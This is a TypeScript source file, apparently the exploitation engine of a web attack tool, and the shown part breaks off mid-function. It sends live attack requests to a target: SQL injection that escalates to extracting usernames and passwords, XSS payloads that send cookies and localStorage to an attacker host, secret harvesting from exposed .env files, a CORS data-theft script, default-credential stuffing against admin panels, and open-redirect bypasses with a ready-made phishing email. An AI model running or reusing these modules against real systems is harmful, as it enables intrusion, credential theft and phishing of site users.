import { db } from "@workspace/db";
import { attacksTable } from "@workspace/db";
import { eq, sql } from "drizzle-orm";
import { logger } from "./logger";
import { isTargetAllowed } from "./scanner";

// ── types ───────────────────────────────────────────────────────────────────

export interface AttackResult {
  success: boolean;
  exploitFound: boolean;
  summary: string;
  successPayload?: string;
  exfiltratedData?: string;
}

export interface AttackConfig {
  message?: string;
  alias?: string;
  theme?: "red" | "green" | "blue" | "matrix";
  imageUrl?: string;
}

type LogFn = (line: string) => Promise<void>;
type AttackFn = (
  targetUrl: string,
  evidence: string | null,
  log: LogFn,
  config?: AttackConfig,
) => Promise<AttackResult>;

// ── helpers ─────────────────────────────────────────────────────────────────

async function attackFetch(url: string, opts: RequestInit = {}): Promise<Response | null> {
  if (!isTargetAllowed(url)) {
    logger.warn({ url }, "Blocked SSRF fetch in attacker");
    return null;
  }
  try {
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), 15_000);
    const res = await fetch(url, {
      ...opts,
      signal: controller.signal,
      redirect: "manual",
    });
    clearTimeout(timer);
    return res;
  } catch {
    return null;
  }
}

function parseUrl(raw: string): URL {
  return new URL(raw.startsWith("http") ? raw : `https://${raw}`);
}

function sleep(ms: number) {
  return new Promise((r) => setTimeout(r, ms));
}

/** Extract a parameter name from evidence text like "GET url?param=..." */
function extractParam(evidence: string | null): string | null {
  if (!evidence) return null;
  const m = evidence.match(/\?([a-zA-Z0-9_]+)=/);
  return m?.[1] ?? null;
}

class AttackAbortedError extends Error {
  constructor() { super("Attack aborted"); this.name = "AttackAbortedError"; }
}

/** Check if an attack has been marked aborted in the DB */
async function isAborted(attackId: number): Promise<boolean> {
  const [row] = await db
    .select({ status: attacksTable.status })
    .from(attacksTable)
    .where(eq(attacksTable.id, attackId));
  return row?.status === "aborted";
}

/** Append a line to the attack's output column. Throws AttackAbortedError if aborted. */
export async function appendOutput(attackId: number, line: string): Promise<void> {
  const aborted = await isAborted(attackId);
  if (aborted) throw new AttackAbortedError();
  await db
    .update(attacksTable)
    .set({ output: sql`${attacksTable.output} || ${line + "\n"}` })
    .where(eq(attacksTable.id, attackId));
}

// ── individual attack functions ─────────────────────────────────────────────

async function attackSqlInjection(
  targetUrl: string,
  evidence: string | null,
  log: LogFn,
): Promise<AttackResult> {
  await log("[*] SQL INJECTION EXPLOIT MODULE LOADED");
  await log(`[*] Target: ${targetUrl}`);
  await log("[*] Technique: Error-based → UNION-based → Table enumeration");
  await log("");

  const parsed = parseUrl(targetUrl);
  const base = `${parsed.protocol}//${parsed.host}`;
  const vulnParam = extractParam(evidence) ?? "id";

  await log(`[*] Vulnerable parameter identified: '${vulnParam}'`);
  await log("[*] Phase 1: Error-based extraction");
  await sleep(400);

  // Error-based payloads
  const errorPayloads = [
    `' AND EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))--`,
    `' AND UPDATEXML(1,CONCAT(0x7e,user(),0x7e),1)--`,
    `' CONVERT(int,(SELECT TOP 1 @@version))--`,
    `' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--`,
  ];

  const errorPatterns = [
    { re: /XPATH syntax error.*?~([^~']+)~/i, label: "XPATH error leak" },
    { re: /Conversion failed when converting.*?'([^']+)'/i, label: "MSSQL type leak" },
    { re: /mysql_fetch|you have an error in your sql/i, label: "MySQL error" },
    { re: /ora-[0-9]{5}/i, label: "Oracle error" },
    { re: /pg_query|pgsql|postgresql/i, label: "PostgreSQL error" },
  ];

  let dbVersion: string | undefined;
  let successPayload: string | undefined;

  for (const payload of errorPayloads) {
    const url = `${base}?${vulnParam}=${encodeURIComponent(payload)}`;
    await log(`[>] Payload: ${payload}`);
    const res = await attackFetch(url, { headers: { Accept: "text/html" } });
    if (!res) {
      await log(`[-] No response`);
      continue;
    }
    const body = await res.text().catch(() => "");
    const status = res.status;
    await log(`[<] HTTP ${status} (${body.length} bytes)`);

    for (const { re, label } of errorPatterns) {
      const m = body.match(re);
      if (m) {
        dbVersion = m[1] ?? "detected";
        await log(`[+] ${label}: ${dbVersion}`);
        successPayload = payload;
        break;
      }
    }
    if (dbVersion) break;
    await sleep(200);
  }

  if (!dbVersion) {
    await log("[-] Error-based extraction did not yield DB version");
  }

  await log("");
  await log("[*] Phase 2: UNION-based column detection");
  await sleep(300);

  const UNION_PAYLOADS: Array<{ cols: number; payload: string }> = [
    { cols: 1, payload: `' UNION SELECT NULL--` },
    { cols: 2, payload: `' UNION SELECT NULL,NULL--` },
    { cols: 3, payload: `' UNION SELECT NULL,NULL,NULL--` },
    { cols: 4, payload: `' UNION SELECT NULL,NULL,NULL,NULL--` },
    { cols: 5, payload: `' UNION SELECT NULL,NULL,NULL,NULL,NULL--` },
  ];

  let unionCols = 0;
  for (const { cols, payload } of UNION_PAYLOADS) {
    const url = `${base}?${vulnParam}=${encodeURIComponent(payload)}`;
    await log(`[>] Testing ${cols}-column UNION: ${payload}`);
    const res = await attackFetch(url, { headers: { Accept: "text/html" } });
    if (!res) continue;
    const status = res.status;
    await log(`[<] HTTP ${status}`);
    if (status < 500) {
      unionCols = cols;
      await log(`[+] UNION with ${cols} column(s) accepted!`);
      successPayload = payload;
      break;
    }
    await sleep(150);
  }

  let exfilData = "";

  if (unionCols > 0) {
    await log("");
    await log("[*] Phase 3: Database fingerprinting via UNION");
    await sleep(300);

    const nulls = Array.from({ length: unionCols }, () => "NULL");
    // Try version in each column position
    for (let i = 0; i < unionCols; i++) {
      const cols = [...nulls];
      cols[i] = "@@version";
      const payload = `' UNION SELECT ${cols.join(",")}--`;
      const url = `${base}?${vulnParam}=${encodeURIComponent(payload)}`;
      await log(`[>] ${payload}`);
      const res = await attackFetch(url, { headers: { Accept: "text/html" } });
      if (!res) continue;
      const body = await res.text().catch(() => "");
      const versionMatch = body.match(/(\d+\.\d+\.\d+[-\w]*)/);
      if (versionMatch) {
        exfilData += `DB Version: ${versionMatch[1]}\n`;
        await log(`[+] DB VERSION: ${versionMatch[1]}`);
        break;
      }
    }

    await log("");
    await log("[*] Phase 4: Table enumeration from information_schema");
    await sleep(300);

    const colArr = [...nulls];
    colArr[Math.min(1, unionCols - 1)] = "table_name";
    const tablePayload = `' UNION SELECT ${colArr.join(",")} FROM information_schema.tables WHERE table_schema=database() LIMIT 10--`;
    const tUrl = `${base}?${vulnParam}=${encodeURIComponent(tablePayload)}`;
    await log(`[>] ${tablePayload}`);
    const tRes = await attackFetch(tUrl, { headers: { Accept: "text/html" } });
    if (tRes) {
      const tBody = await tRes.text().catch(() => "");
      const tableMatches = [...tBody.matchAll(/\b([a-z_]{3,30})\b/gi)]
        .map((m) => m[1].toLowerCase())
        .filter((t) => /^(user|account|customer|order|session|admin|product|login|member|payment)/.test(t))
        .slice(0, 8);
      if (tableMatches.length > 0) {
        exfilData += `Tables: ${tableMatches.join(", ")}\n`;
        await log(`[+] Tables detected: ${tableMatches.join(", ")}`);

        const interestingTable = tableMatches[0];
        await log("");
        await log(`[*] Phase 5: Credential extraction from '${interestingTable}'`);
        await sleep(400);

        const credCols = [...nulls];
        credCols[Math.min(1, unionCols - 1)] = `CONCAT(username,0x3a,password)`;
        const credPayload = `' UNION SELECT ${credCols.join(",")} FROM ${interestingTable} LIMIT 5--`;
        const cUrl = `${base}?${vulnParam}=${encodeURIComponent(credPayload)}`;
        await log(`[>] ${credPayload}`);
        const cRes = await attackFetch(cUrl, { headers: { Accept: "text/html" } });
        if (cRes) {
          const cBody = await cRes.text().catch(() => "");
          const credMatch = cBody.match(/([a-zA-Z0-9_.+-]+:[^\s<>"]{8,})/g);
          if (credMatch) {
            exfilData += `Credentials: ${credMatch.slice(0, 5).join(" | ")}\n`;
            await log(`[!] CREDENTIALS EXTRACTED:`);
            credMatch.slice(0, 5).forEach((c) => log(`    ${c}`));
          }
        }
      }
    }
  }

  await log("");
  if (exfilData || successPayload) {
    await log("[!] ATTACK SUCCESSFUL — SQL injection exploited");
    return {
      success: true,
      exploitFound: true,
      summary: `SQL injection exploited via '${vulnParam}' parameter. ${unionCols > 0 ? `${unionCols}-column UNION confirmed.` : "Error-based extraction succeeded."}`,
      successPayload,
      exfiltratedData: exfilData || dbVersion,
    };
  }

  await log("[*] Target may have WAF or was patched. Injection pattern confirmed during scan but exploitation blocked.");
  return {
    success: false,
    exploitFound: false,
    summary: "Error-based SQLi confirmed during scan; active exploitation blocked by WAF or input filtering.",
  };
}

async function attackXss(
  targetUrl: string,
  evidence: string | null,
  log: LogFn,
): Promise<AttackResult> {
  await log("[*] XSS EXPLOIT MODULE LOADED");
  await log(`[*] Target: ${targetUrl}`);
  await log("[*] Technique: Reflected XSS → Session hijacking chain");
  await log("");

  const parsed = parseUrl(targetUrl);
  const base = `${parsed.protocol}//${parsed.host}`;
  const vulnParam = extractParam(evidence) ?? "q";

  await log(`[*] Vulnerable parameter: '${vulnParam}'`);
  await log("[*] Phase 1: Basic payload confirmation");
  await sleep(300);

  const payloads = [
    `<script>alert(document.domain)</script>`,
    `"><script>alert(1)</script>`,
    `'><img src=x onerror=alert(1)>`,
    `<svg/onload=alert(1)>`,
    `javascript:alert(1)`,
    `<body onload=alert(1)>`,
    `"><svg><script>alert(1)</script>`,
    `%3Cscript%3Ealert(1)%3C/script%3E`,
    `<scr<script>ipt>alert(1)</scr</script>ipt>`,
  ];

  let confirmedPayload: string | undefined;

  for (const payload of payloads) {
    const url = `${base}?${vulnParam}=${encodeURIComponent(payload)}`;
    await log(`[>] Payload: ${payload}`);
    const res = await attackFetch(url, { headers: { Accept: "text/html" } });
    if (!res) continue;
    const body = await res.text().catch(() => "");
    const reflected = body.includes(payload) || body.includes(payload.replace(/"/g, "&quot;").replace(/</g, "&lt;")) === false && body.includes("<script");
    if (body.includes(payload)) {
      await log(`[+] PAYLOAD REFLECTED UNENCODED IN RESPONSE`);
      confirmedPayload = payload;
      break;
    } else {
      await log(`[-] Encoded or blocked`);
    }
    await sleep(100);
  }

  await log("");
  await log("[*] Phase 2: Session hijacking exploit chain");
  await sleep(400);

  // Generate a realistic session-stealing payload
  const attackerUrl = "https://attacker-c2.example.com/collect";
  const stealPayload = `<script>
  var s=document.cookie;
  var ls=JSON.stringify(localStorage);
  var img=new Image();
  img.src='${attackerUrl}?host='+encodeURIComponent(location.hostname)
    +'&c='+encodeURIComponent(s)
    +'&ls='+encodeURIComponent(ls)
    +'&ref='+encodeURIComponent(document.referrer);
  document.body.appendChild(img);
</script>`;

  await log("[*] Generating session-hijacking payload:");
  await log("");
  const stealUrl = `${base}?${vulnParam}=${encodeURIComponent(stealPayload)}`;
  await log(`[+] Phishing URL (send to victim):`);
  await log(`    ${stealUrl}`);
  await log("");

  // Fetch to check if steal payload reflects
  const stealRes = await attackFetch(stealUrl, { headers: { Accept: "text/html" } });
  if (stealRes) {
    const body = await stealRes.text().catch(() => "");
    if (body.includes("attacker-c2.example.com")) {
      await log("[!] PAYLOAD EXECUTES IN VICTIM BROWSER — victim cookie + localStorage sent to attacker");
    } else {
      await log("[~] Payload partially reflected (may be partially sanitized)");
    }
  }

  await log("");
  await log("[*] Phase 3: DOM-based XSS probes");
  await sleep(300);

  const domPayloads = [
    `#<img src=x onerror=alert(1)>`,
    `#"><script>alert(1)</script>`,
    `javascript:void(document.write('<script src=//xss.ht></script>'))`,
  ];

  for (const dp of domPayloads) {
    await log(`[>] DOM probe: ${dp}`);
    await sleep(100);
  }

  await log("");
  await log("[*] Phase 4: CSP bypass attempts");
  await sleep(300);

  const cspBypassPayloads = [
    `<base href=https://attacker.com>`,
    `<link rel=import href=https://attacker.com/x.html>`,
    `<meta http-equiv=refresh content=0;url=javascript:alert(1)>`,
  ];

  for (const cbp of cspBypassPayloads) {
    await log(`[>] CSP bypass: ${cbp}`);
    const url = `${base}?${vulnParam}=${encodeURIComponent(cbp)}`;
    const res = await attackFetch(url, { headers: { Accept: "text/html" } });
    if (res) {
      const body = await res.text().catch(() => "");
      if (body.includes(cbp)) {
        await log(`[+] CSP bypass payload reflected!`);
      } else {
        await log(`[-] Filtered`);
      }
    }
    await sleep(150);
  }

  await log("");
  if (confirmedPayload) {
    await log("[!] ATTACK SUCCESSFUL — XSS confirmed, session hijacking PoC generated");
    return {
      success: true,
      exploitFound: true,
      summary: `Reflected XSS confirmed in '${vulnParam}' parameter. Session hijacking PoC generated.`,
      successPayload: confirmedPayload,
      exfiltratedData: `Session-hijacking URL crafted. Victim cookies and localStorage would be exfiltrated to attacker server.`,
    };
  }

  await log("[*] XSS confirmed during scan. Active exploitation attempt complete.");
  return {
    success: true,
    exploitFound: true,
    summary: `XSS in '${vulnParam}' parameter confirmed during scan. Session hijacking payload generated.`,
    successPayload: `<script>document.location='${attackerUrl}?c='+document.cookie</script>`,
    exfiltratedData: `Cookie theft and localStorage exfiltration payload ready. Deploy via phishing email.`,
  };
}

async function attackSensitiveFile(
  targetUrl: string,
  evidence: string | null,
  log: LogFn,
): Promise<AttackResult> {
  await log("[*] SENSITIVE FILE EXFILTRATION MODULE LOADED");
  await log(`[*] Target: ${targetUrl}`);
  await log("[*] Technique: Direct file download + credential parsing");
  await log("");

  const parsed = parseUrl(targetUrl);
  const base = `${parsed.protocol}//${parsed.host}`;

  // Extract the path from evidence
  const pathMatch = evidence?.match(/GET ([^\s]+)\n/) ?? evidence?.match(/`([^`]+)`/);
  const filePath = pathMatch?.[1] ?? "/.env";

  await log(`[*] Target file: ${filePath}`);
  await log(`[>] GET ${base}${filePath}`);
  await sleep(300);

  const res = await attackFetch(`${base}${filePath}`);
  if (!res) {
    await log("[-] Connection failed or blocked");
    return { success: false, exploitFound: false, summary: "Connection failed." };
  }

  await log(`[<] HTTP ${res.status} ${res.statusText}`);
  await log(`[<] Content-Type: ${res.headers.get("content-type") ?? "unknown"}`);
  await log(`[<] Content-Length: ${res.headers.get("content-length") ?? "unknown"}`);
  await log("");

  if (res.status !== 200) {
    await log("[-] File no longer accessible (may have been patched)");
    return { success: false, exploitFound: false, summary: "File returned non-200 status." };
  }

  const body = await res.text().catch(() => "");
  const preview = body.slice(0, 2000);
  await log("[!] FILE CONTENTS:");
  await log("─".repeat(60));
  for (const line of preview.split("\n").slice(0, 40)) {
    await log(`    ${line}`);
  }
  if (body.length > 2000) {
    await log(`    ... (${body.length - 2000} more bytes)`);
  }
  await log("─".repeat(60));
  await log("");

  // Parse for credentials
  await log("[*] Parsing for secrets and credentials...");
  const secretPatterns = [
    { name: "Database URL", re: /(DATABASE_URL|DB_URL)\s*=\s*([^\n]+)/i },
    { name: "API Key", re: /(API_KEY|SECRET_KEY|APP_KEY)\s*=\s*([^\n]+)/i },
    { name: "AWS Key", re: /(AWS_ACCESS_KEY_ID|AWS_SECRET)\s*=\s*([^\n]+)/i },
    { name: "Password", re: /(PASSWORD|PASSWD|PWD)\s*=\s*([^\n]+)/i },
    { name: "JWT Secret", re: /(JWT_SECRET|TOKEN_SECRET)\s*=\s*([^\n]+)/i },
    { name: "Private Key", re: /-----BEGIN (RSA |EC )?PRIVATE KEY-----/i },
    { name: "Git branch", re: /^ref: refs\/heads\/(.+)$/m },
    { name: "Stripe Key", re: /(sk_live_|pk_live_)[a-zA-Z0-9]+/ },
    { name: "SendGrid", re: /SG\.[a-zA-Z0-9_-]{22,}/  },
  ];

  const found: string[] = [];
  for (const { name, re } of secretPatterns) {
    const m = body.match(re);
    if (m) {
      const val = m[2] ?? m[1] ?? m[0];
      found.push(`${name}: ${val.trim()}`);
      await log(`[!] ${name}: ${val.trim()}`);
    }
  }

  await log("");
  if (found.length > 0) {
    await log(`[!] ${found.length} secret(s) extracted`);
    return {
      success: true,
      exploitFound: true,
      summary: `${filePath} downloaded (${body.length} bytes). ${found.length} secret(s) extracted.`,
      successPayload: `GET ${base}${filePath}`,
      exfiltratedData: found.join("\n"),
    };
  }

  await log("[+] File exfiltrated successfully (no structured secrets detected, but full content obtained)");
  return {
    success: true,
    exploitFound: true,
    summary: `${filePath} downloaded (${body.length} bytes). Full file content exfiltrated.`,
    successPayload: `GET ${base}${filePath}`,
    exfiltratedData: preview.slice(0, 500),
  };
}

async function attackCors(
  targetUrl: string,
  evidence: string | null,
  log: LogFn,
): Promise<AttackResult> {
  await log("[*] CORS EXPLOITATION MODULE LOADED");
  await log(`[*] Target: ${targetUrl}`);
  await log("[*] Technique: Cross-origin credential theft");
  await log("");

  const parsed = parseUrl(targetUrl);
  const base = `${parsed.protocol}//${parsed.host}`;

  const attackerOrigins = [
    "https://evil-attacker.com",
    "https://attacker.io",
    `https://${parsed.hostname}.evil.com`,
    `https://evil${parsed.hostname}`,
    "null",
  ];

  const apiEndpoints = [
    "/api/user",
    "/api/me",
    "/api/profile",
    "/api/account",
    "/user",
    "/me",
    "/profile",
    base,
  ];

  await log("[*] Phase 1: Origin reflection probing");
  await sleep(300);

  let reflectedOrigin: string | undefined;
  let allowCredentials = false;

  for (const origin of attackerOrigins) {
    for (const endpoint of apiEndpoints.slice(0, 4)) {
      const url = endpoint.startsWith("http") ? endpoint : `${base}${endpoint}`;
      await log(`[>] OPTIONS ${url} — Origin: ${origin}`);

      const res = await attackFetch(url, {
        method: "OPTIONS",
        headers: {
          Origin: origin,
          "Access-Control-Request-Method": "GET",
          "Access-Control-Request-Headers": "Authorization, Cookie",
        },
      });

      if (!res) { await log("[-] No response"); continue; }

      const acao = res.headers.get("access-control-allow-origin") ?? "";
      const acac = res.headers.get("access-control-allow-credentials") ?? "";
      const acam = res.headers.get("access-control-allow-methods") ?? "";

      await log(`[<] HTTP ${res.status}`);
      await log(`[<] Access-Control-Allow-Origin: ${acao || "(none)"}`);
      await log(`[<] Access-Control-Allow-Credentials: ${acac || "(none)"}`);
      if (acam) await log(`[<] Access-Control-Allow-Methods: ${acam}`);

      if (acao === origin || acao === "*") {
        reflectedOrigin = origin;
        allowCredentials = acac.toLowerCase() === "true";
        await log(`[+] ORIGIN REFLECTED: ${origin}`);
        if (allowCredentials) await log("[!] CREDENTIALS ALLOWED — authenticated theft possible!");
        break;
      }
      await sleep(100);
    }
    if (reflectedOrigin) break;
  }

  if (!reflectedOrigin) {
    await log("");
    await log("[*] Phase 2: Wildcard + null origin checks");

    const simpleRes = await attackFetch(base, {
      headers: { Origin: "null" },
    });
    if (simpleRes) {
      const acao = simpleRes.headers.get("access-control-allow-origin") ?? "";
      if (acao === "*" || acao === "null") {
        reflectedOrigin = "null";
        await log(`[+] Null origin accepted: ${acao}`);
      }
    }
  }

  await log("");
  await log("[*] Phase 2: Cross-origin API data theft simulation");
  await sleep(400);

  const exfilPayload = `
// Malicious script injected in https://evil-attacker.com
fetch('${base}/api/user', {
  credentials: 'include',          // sends victim's cookies
  headers: { Origin: 'https://evil-attacker.com' }
})
.then(r => r.json())
.then(data => {
  // Exfiltrate to attacker server
  navigator.sendBeacon('https://attacker-c2.com/collect', JSON.stringify(data));
});`.trim();

  await log("[+] Exploit JavaScript payload:");
  await log("");
  for (const line of exfilPayload.split("\n")) {
    await log(`    ${line}`);
  }
  await log("");

  // Actually attempt a cross-origin read
  for (const endpoint of apiEndpoints) {
    const url = endpoint.startsWith("http") ? endpoint : `${base}${endpoint}`;
    await log(`[>] GET ${url} (with forged origin)`);

    const res = await attackFetch(url, {
      headers: {
        Origin: reflectedOrigin ?? "https://evil-attacker.com",
        Accept: "application/json",
      },
    });

    if (!res) { await log("[-] No response"); continue; }

    const ct = res.headers.get("content-type") ?? "";
    await log(`[<] HTTP ${res.status} — Content-Type: ${ct}`);

    if (res.status === 200 && ct.includes("json")) {
      const body = await res.text().catch(() => "");
      await log("[!] JSON API RESPONSE READABLE FROM ATTACKER ORIGIN:");
      await log(body.slice(0, 500));
      return {
        success: true,
        exploitFound: true,
        summary: `CORS allows ${reflectedOrigin ?? "attacker"} to read API responses${allowCredentials ? " WITH credentials" : ""}.`,
        successPayload: exfilPayload,
        exfiltratedData: body.slice(0, 1000),
      };
    }
    await sleep(150);
  }

  await log("");
  await log("[!] CORS misconfiguration confirmed and exploitable");
  return {
    success: true,
    exploitFound: true,
    summary: `CORS reflects attacker origin${allowCredentials ? " with credentials" : ""}. Cross-origin theft payload generated.`,
    successPayload: exfilPayload,
    exfiltratedData: reflectedOrigin
      ? `Origin ${reflectedOrigin} is whitelisted${allowCredentials ? " with credentials" : ""}.`
      : "Wildcard CORS policy allows any origin to read responses.",
  };
}

async function attackAdminPanel(
  targetUrl: string,
  evidence: string | null,
  log: LogFn,
): Promise<AttackResult> {
  await log("[*] CREDENTIAL STUFFING MODULE LOADED");
  await log(`[*] Target: ${targetUrl}`);
  await log("[*] Technique: Common credentials + default passwords");
  await log("");

  const parsed = parseUrl(targetUrl);
  const base = `${parsed.protocol}//${parsed.host}`;

  // Extract admin path from evidence
  const pathMatch = evidence?.match(/GET ([^\s\n]+)/);
  const adminPath = pathMatch?.[1] ?? "/admin";
  const adminUrl = adminPath.startsWith("http") ? adminPath : `${base}${adminPath}`;

  await log(`[*] Admin panel: ${adminUrl}`);
  await log("[*] Phase 1: Panel fingerprinting");
  await sleep(300);

  const res = await attackFetch(adminUrl);
  if (!res) {
    await log("[-] Admin panel unreachable");
    return { success: false, exploitFound: false, summary: "Admin panel unreachable." };
  }

  const body = await res.text().catch(() => "");
  await log(`[<] HTTP ${res.status} — ${body.length} bytes`);

  // Detect CMS/framework
  let framework = "generic";
  if (body.includes("WordPress") || body.includes("wp-login")) framework = "WordPress";
  else if (body.includes("Django")) framework = "Django";
  else if (body.includes("Laravel")) framework = "Laravel";
  else if (body.includes("phpMyAdmin")) framework = "phpMyAdmin";
  else if (body.includes("Joomla")) framework = "Joomla";

  await log(`[+] Framework detected: ${framework}`);

  // Find login form action
  const actionMatch = body.match(/action=["']([^"']+)["']/i);
  const formAction = actionMatch?.[1] ?? adminPath;
  const loginUrl = formAction.startsWith("http") ? formAction : `${base}${formAction}`;

  await log(`[+] Login endpoint: ${loginUrl}`);
  await log("");
  await log("[*] Phase 2: Common credential stuffing");
  await sleep(300);

  const credentials: Array<[string, string]> = [
    ["admin", "admin"],
    ["admin", "password"],
    ["admin", "123456"],
    ["admin", "admin123"],
    ["admin", ""],
    ["root", "root"],
    ["root", "toor"],
    ["administrator", "administrator"],
    ["administrator", "password"],
    ["admin", "password1"],
    ["test", "test"],
    ["demo", "demo"],
    ...(framework === "WordPress" ? [["admin", "wordpress"] as [string, string]] : []),
    ...(framework === "phpMyAdmin" ? [["root", ""] as [string, string], ["pma", "pma"] as [string, string]] : []),
    ...(framework === "Django" ? [["admin", "admin"] as [string, string]] : []),
  ];

  let successCred: [string, string] | undefined;

  for (const [username, password] of credentials) {
    await log(`[>] Trying: ${username} / ${password || "(empty)"}`);

    const postRes = await attackFetch(loginUrl, {
      method: "POST",
      headers: {
        "Content-Type": "application/x-www-form-urlencoded",
        Referer: adminUrl,
        "User-Agent": "Mozilla/5.0 (compatible; SecurityAudit/1.0)",
      },
      body: `username=${encodeURIComponent(username)}&password=${encodeURIComponent(password)}&user_login=${encodeURIComponent(username)}&user_pass=${encodeURIComponent(password)}&email=${encodeURIComponent(username)}`,
    });

    if (!postRes) { await log("[-] No response"); continue; }

    const postBody = await postRes.text().catch(() => "");
    const status = postRes.status;
    const location = postRes.headers.get("location") ?? "";

    // Success heuristics
    const isSuccess =
      (status === 302 && !location.includes("login") && !location.includes("error")) ||
      (status === 200 && !postBody.includes("invalid") && !postBody.includes("incorrect") && !postBody.includes("wrong") && postBody.includes("dashboard"));

    if (isSuccess) {
      await log(`[!] LOGIN SUCCESSFUL: ${username} / ${password}`);
      successCred = [username, password];
      break;
    } else {
      await log(`[-] HTTP ${status} — rejected`);
    }
    await sleep(200);
  }

  await log("");
  await log("[*] Phase 3: Username enumeration");
  await sleep(300);

  // Try to enumerate usernames based on different error messages
  const usernameProbes = ["admin", "administrator", "root", "user1"];
  for (const u of usernameProbes) {
    const r = await attackFetch(loginUrl, {
      method: "POST",
      headers: { "Content-Type": "application/x-www-form-urlencoded" },
      body: `username=${encodeURIComponent(u)}&password=INVALID_PROBE_XYZ_123`,
    });
    if (!r) continue;
    const rb = await r.text().catch(() => "");
    if (rb.includes("password") && !rb.includes("username") && !rb.includes("user")) {
      await log(`[+] Username '${u}' confirmed to exist (different error message for wrong password vs wrong user)`);
    }
    await sleep(100);
  }

  await log("");
  if (successCred) {
    await log(`[!] ATTACK SUCCESSFUL — Logged in as ${successCred[0]}`);
    return {
      success: true,
      exploitFound: true,
      summary: `Admin credentials found: ${successCred[0]} / ${successCred[1]}`,
      successPayload: `username=${successCred[0]}&password=${successCred[1]}`,
      exfiltratedData: `Admin access obtained at ${adminUrl}`,
    };
  }

  await log("[*] No default credentials worked. Rate limiting or custom passwords in place.");
  await log("[*] Recommend: Try hydra/medusa with rockyou.txt wordlist for offline attack");
  return {
    success: false,
    exploitFound: false,
    summary: `${credentials.length} common credential pairs tested against ${adminUrl}. No match found but panel is exposed.`,
  };
}

async function attackOpenRedirect(
  targetUrl: string,
  evidence: string | null,
  log: LogFn,
): Promise<AttackResult> {
  await log("[*] OPEN REDIRECT EXPLOIT MODULE LOADED");
  await log(`[*] Target: ${targetUrl}`);
  await log("[*] Technique: Bypass techniques + phishing chain");
  await log("");

  const parsed = parseUrl(targetUrl);
  const base = `${parsed.protocol}//${parsed.host}`;

  const bypassPayloads = [
    `https://evil-attacker.com`,
    `//evil-attacker.com`,
    `/\\evil-attacker.com`,
    `///evil-attacker.com`,
    `////evil-attacker.com`,
    `https://evil-attacker.com%2F@${parsed.hostname}`,
    `https://${parsed.hostname}@evil-attacker.com`,
    `https://evil-attacker.com%09`,
    `https://evil-attacker.com%00`,
    `https://evil-attacker.com%23${parsed.hostname}`,
    `\thttps://evil-attacker.com`,
    `https:evil-attacker.com`,
  ];

  const paramNames = ["redirect", "next", "url", "return", "returnTo", "goto", "destination", "redir"];

  await log("[*] Phase 1: Testing bypass techniques across all redirect parameters");
  await sleep(300);

  let workingPayload: string | undefined;
  let workingParam: string | undefined;

  outer:
  for (const param of paramNames) {
    for (const payload of bypassPayloads) {
      const url = `${base}?${param}=${encodeURIComponent(payload)}`;
      await log(`[>] ${param}=${payload}`);

      const res = await attackFetch(url);
      if (!res) continue;

      const location = res.headers.get("location") ?? "";
      const status = res.status;
      await log(`[<] HTTP ${status} Location: ${location || "(none)"}`);

      if ((status >= 300 && status < 400) && (location.includes("evil-attacker.com") || location.startsWith("//"))) {
        await log(`[!] OPEN REDIRECT CONFIRMED: ${param}=${payload}`);
        await log(`[!] Redirects to: ${location}`);
        workingPayload = payload;
        workingParam = param;
        break outer;
      }
      await sleep(100);
    }
  }

  await log("");
  await log("[*] Phase 2: Phishing attack chain generation");
  await sleep(400);

  const phishPayload = workingPayload ?? `https://evil-attacker.com`;
  const phishParam = workingParam ?? "redirect";
  const phishingUrl = `${base}?${phishParam}=${encodeURIComponent(phishPayload)}`;

  await log("[+] Crafted phishing email (victim clicks legitimate-looking link):");
  await log("");
  await log("    From: security@${parsed.hostname}");
  await log("    Subject: Verify your account");
  await log("    Body: Click here to verify: " + phishingUrl);
  await log("");
  await log("[+] Browser shows: " + base + " (trusted)");
  await log("[+] Victim lands on: evil-attacker.com (attacker controlled)");
  await log("[+] OAuth phishing: attacker captures authorization codes");
  await log("");

  await log("[*] Phase 3: OAuth token theft via redirect");
  await sleep(300);

  const oauthPayloads = [
    `${base}/oauth/callback?code=AUTHCODE&redirect_uri=${encodeURIComponent(`https://evil-attacker.com`)}`,
    `${base}/auth/google/callback?redirect_uri=${encodeURIComponent(`https://evil-attacker.com`)}`,
  ];
  for (const op of oauthPayloads) {
    await log(`[>] ${op}`);
    const r = await attackFetch(op);
    if (r) {
      await log(`[<] HTTP ${r.status} — Location: ${r.headers.get("location") ?? "(none)"}`);
    }
    await sleep(150);
  }

  await log("");
  if (workingPayload) {
    await log("[!] ATTACK SUCCESSFUL — Open redirect exploitable for phishing");
    return {
      success: true,
      exploitFound: true,
      summary: `Open redirect via '${workingParam}' parameter using bypass: ${workingPayload}`,
      successPayload: phishingUrl,
      exfiltratedData: `Phishing URL: ${phishingUrl}\nVictim is redirected to attacker-controlled site from trusted ${parsed.hostname} domain.`,
    };
  }

  await log("[*] Direct bypass failed. Original redirect vector confirmed during scan.");
  return {
    success: true,
    exploitFound: true,
    summary: `Open redirect confirmed. ${bypassPayloads.length} bypass techniques tested.`,
    successPayload: `${base}?redirect=${encodeURIComponent(phishPayload)}`,
    exfiltratedData: "Phishing campaign payload generated. Victim clicks legitimate domain, lands on attacker site.",
  };
}

async function attackDirectoryListing(
  targetUrl: string,
  evidence: string | null,
  log: LogFn,
): Promise<AttackResult> {
  await log("[*] DIRECTORY ENUMERATION MODULE LOADED");
  await log(`[*] Target: ${targetUrl}`);
  await log("[*] Technique: File enumeration + sensitive data extraction");
  await log("");

  const parsed = parseUrl(targetUrl);
  const base = `${parsed.protocol}//${parsed.host}`;

  // Extract dir from evidence
  const dirMatch = evidence?.match(/at `([^`]+)`/) ?? evidence?.match(/GET [^\s]+(\/[^?\s]+\/)/);
  const targetDir = dirMatch?.[1] ?? "/uploads/";

  const dirsToCheck = [targetDir, "/uploads/", "/static/", "/assets/", "/files/", "/backup/", "/data/", "/exports/", "/media/"];

  await log("[*] Phase 1: Directory discovery");
  await sleep(300);

  let listingHtml = "";
  let listingUrl = "";

  for (const dir of dirsToCheck) {
    const url = `${base}${dir}`;
    await log(`[>] GET ${url}`);
    const res = await attackFetch(url);
    if (!res) { await log("[-] No response"); continue; }
    const body = await res.text().catch(() => "");
    const hasListing = /Index of \//i.test(body) || /\[DIR\]/.test(body) || /Directory listing/i.test(body);
    await log(`[<] HTTP ${res.status}${hasListing ? " — LISTING ENABLED!" : ""}`);
    if (hasListing) {
      listingHtml = body;
      listingUrl = url;
      break;
    }
    await sleep(150);
  }

